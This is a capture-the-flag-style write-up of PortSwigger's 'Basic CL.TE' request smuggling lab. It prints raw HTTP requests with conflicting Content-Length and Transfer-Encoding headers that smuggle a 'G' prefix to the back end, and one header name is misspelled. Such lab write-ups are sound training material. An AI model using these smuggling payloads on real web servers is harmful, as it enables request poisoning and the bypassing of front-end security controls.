---
title: "Basic CL.TE Vulnerability | PortSwigger"
description: >-
  Basic CL.TE Vulnerability notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Basic CL.TE Vulnerability

### HTTP Request Smuggling, Basic CL.TE Vulnerability

{% embed URL="https://portswigger.net/web-security/request-smuggling/lab-basic-cl-te" %}

In this lab, the infrastructure consists of a frontal server and a back server. The front server **does not support chunked encoding** and **rejects any query that does not use GET or POST** methods.

The objective is to **smuggle a query to the back-end** server so that **the following query interpreted by the server appears to use the `GPOST`** method.

> Note:/
" Even if the lab accepts HTTP/2, the necessary technique is based exclusively on HTTP/1. The protocol must be changed manually in Burp Repeater via the  Request attributes  section of the Inspector.

> Tip:/
> Manually handling lengths in a request smuggling attack can be complex. The Burp extension  HTTP Request Smuggler, available in the BApp Store, can facilitate this task.

#### ** Valid Example Observed**

The following request was accepted:

```http
POST / HTTP/1.1
Host: 0acc00e204b4e3ae81f82028009c00eb.web-security-academy.net
Content-Length: 13
Tranfer-Encoding: chunked

3
abc
0


```

#### **Error by Changing the Final Size**

If the `0` terminal is replaced by an invalid character (e.g. `X`), the server reports an error:

```
3
abc
X
```

<figure><img src="../../.gitbook/assets/{4E06864B-7E0B-4875-823B-C2520D0196A2}.png" alt=""><figcaption></figcaption></figure>

#### **Add Final Character to Inject `G`**

By placing a `G` after the final chunk, you can prepare the smuggled request for the backend:

```http
POST / HTTP/1.1
Host: 0acc00e204b4e3ae81f82028009c00eb.web-security-academy.net
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

<figure><img src="../../.gitbook/assets/{09FED763-5F56-49D0-9792-4171F40CDC3E}.png" alt=""><figcaption></figcaption></figure>
